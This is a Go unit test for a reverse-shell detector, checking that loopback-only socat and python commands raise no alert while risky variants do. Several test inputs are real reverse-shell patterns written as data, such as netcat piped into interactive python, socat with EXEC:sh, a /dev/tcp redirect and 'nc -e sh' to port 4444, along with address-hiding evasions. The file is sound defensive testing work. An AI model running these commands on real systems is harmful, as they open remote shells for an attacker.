package monitor

import "testing"

// TestLoopbackReviewR1Scenarios pins the scenario list the correctness
// review of the first round ran: loopback-only dev tooling alerts nothing,
// and everything that can reach past this machine — an interactive python
// run, an unbound listen, a remote address a dropped redirection hid — keeps
// its alert.
func TestLoopbackReviewR1Scenarios(t *testing.T) {
	loop := `import socket;s=socket.socket();s.connect(("127.0.0.1",5432))`
	py := func(code string) []string { return []string{"python3", "-c", code} }
	so := func(a ...string) []string { return append([]string{"socat"}, a...) }
	sh := func(code string) []string { return []string{"bash", "-c", code} }
	for _, tc := range []struct {
		id   string
		want int
		argv []string
	}{
		// loopback-only dev tooling
		{"socat crnl", 0, so("-", "TCP:127.0.0.1:25,crnl")},
		{"socat crlf", 0, so("-", "TCP:localhost:80,crlf")},
		{"socat ignoreeof", 0, so("STDIN,ignoreeof", "TCP:127.0.0.1:80")},
		{"socat /dev/null probe", 0, so("/dev/null", "TCP:127.0.0.1:5432")},
		{"socat OPEN file", 0, so("-u", "OPEN:/tmp/f", "TCP:127.0.0.1:9000")},
		{"socat shut-none", 0, so("-", "TCP:127.0.0.1:80,shut-none")},
		{"socat connect-timeout", 0, so("-", "TCP:127.0.0.1:80,connect-timeout=2")},
		{"socat mapped v6", 0, so("-", "TCP6:[::ffff:127.0.0.1]:80")},
		{"socat version flag", 0, so("-V")},
		{"herestring", 0, sh(`socat - TCP:127.0.0.1:6379 <<< PING`)},
		{"heredoc", 0, sh("socat - TCP:127.0.0.1:6379 <<EOF\nPING\nEOF")},
		{"line continuation", 0, sh("socat TCP-LISTEN:8080,bind=127.0.0.1,fork \\\n  TCP:127.0.0.1:3000")},
		{"trailing continuation", 0, sh("socat - TCP:127.0.0.1:3000\\\n")},
		{"pipe", 0, sh(`echo PING | socat - TCP:127.0.0.1:6379 | head -1`)},
		{"background log", 0, sh(`socat TCP-LISTEN:8080,bind=127.0.0.1,fork TCP:127.0.0.1:3000 >/tmp/l 2>&1 &`)},
		{"amp redirect", 0, sh(`socat - TCP:127.0.0.1:3000 &>/tmp/x`)},
		{"rw redirect", 0, sh(`socat - TCP:127.0.0.1:3000 <> /tmp/x`)},
		{"wait loop socat", 0, sh(`until socat -u /dev/null TCP:127.0.0.1:5432; do sleep 1; done`)},
		{"wait loop python", 0, sh(`until python3 -c 'import socket;s=socket.create_connection(("localhost",5432),1)' 2>/dev/null; do sleep 1; done`)},
		{"python double-quoted", 0, sh(`python3 -c "import socket; s=socket.socket(); s.connect(('127.0.0.1', 5432)); print('ok')"`)},
		{"python http request", 0, py("import socket\ns=socket.create_connection((\"127.0.0.1\",8080))\ns.sendall(b\"GET / HTTP/1.1\\r\\nHost: localhost\\r\\n\\r\\n\")\nprint(s.recv(4096).decode())")},
		{"python struct.pack", 0, py(`import socket,struct;s=socket.create_connection(("127.0.0.1",1));s.send(struct.pack(">I",1))`)},
		{"python select.select", 0, py(`import socket,select;s=socket.create_connection(("127.0.0.1",1));print(select.select([s],[],[],1))`)},
		{"python errno", 0, py(`import socket,errno;s=socket.socket();r=s.connect_ex(("127.0.0.1",1));print(r==errno.ECONNREFUSED)`)},
		{"python sys.stdout.write", 0, py(`import socket,sys;s=socket.create_connection(("127.0.0.1",1));sys.stdout.write("ok")`)},
		{"python makefile", 0, py(`import socket;s=socket.create_connection(("127.0.0.1",1));print(s.makefile().readline())`)},
		{"python try except", 0, py("import socket\ntry:\n  socket.create_connection((\"127.0.0.1\",1),timeout=1).close()\n  print(\"open\")\nexcept OSError as e:\n  print(\"closed\",e)")},
		{"python from in message", 0, py(`import socket;s=socket.create_connection(("127.0.0.1",1));print("reply from db",s.recv(9))`)},
		{"python open in message", 0, py(`import socket;s=socket.socket();print("open" if s.connect_ex(("127.0.0.1",80))==0 else "closed")`)},
		// everything else keeps the alert
		{"python -i", 1, []string{"python3", "-i", "-c", loop}},
		{"python -ic", 1, []string{"python3", "-ic", loop}},
		{"payload -i", 1, sh(`nc 10.0.0.1 4444 | python3 -i -c '` + loop + `'`)},
		{"PYTHONINSPECT", 1, sh(`PYTHONINSPECT=1 python3 -c '` + loop + `'`)},
		{"python unbound listen", 1, py(`import socket;socket.socket().connect_ex(("127.0.0.1",1));s=socket.socket();s.listen(1);c=s.accept()[0];c.sendall(b"x")`)},
		{"python help", 1, py(loop + `;help(str)`)},
		{"python fileno", 1, py(loop + `;x=socket.socket(fileno=3)`)},
		{"python concatenated host", 1, py(`import socket;s=socket.socket();s.connect(("127.0.0.1" ".example.com",1))`)},
		{"python aliased connect", 1, py(loop + `;f=s.connect;f(("10.0.0.1",1))`)},
		{"python dot space host", 1, py(loop + `;s. connect(("10.0.0.1",1))`)},
		{"python sendto", 1, py(loop + `;s.sendto(b"x",("10.0.0.1",1))`)},
		{"socat listener without bind", 1, so("TCP-LISTEN:80", "TCP:127.0.0.1:1")},
		{"socat listener remote bind", 1, so("TCP-LISTEN:8080,bind=10.0.0.1", "TCP:127.0.0.1:1")},
		{"socat three addresses", 1, so("-", "TCP:127.0.0.1:1", "TCP:127.0.0.1:2")},
		{"socat EXEC", 1, so("TCP:127.0.0.1:1", "EXEC:sh")},
		{"socat remote", 1, so("TCP:10.0.0.1:1", "TCP:127.0.0.1:1")},
		{"redirect hides address", 1, sh(`socat - 2>&1 TCP:10.0.0.1:4444`)},
		{"remote after redirect", 1, sh(`socat - >/tmp/x TCP:10.0.0.1:4444`)},
		{"/dev/tcp redirect", 1, sh(`socat - TCP:127.0.0.1:1 > /dev/tcp/10.0.0.1/4444`)},
		{"remote process substitution", 1, sh(`socat - TCP:127.0.0.1:1 > >(nc -e sh 10.0.0.1 1)`)},
	} {
		if got := len(DetectReverseShells([]Process{argvProcess(tc.argv[0], tc.argv...)})); got != tc.want {
			t.Errorf("%s: got %d alerts, want %d (%q)", tc.id, got, tc.want, tc.argv)
		}
	}
}
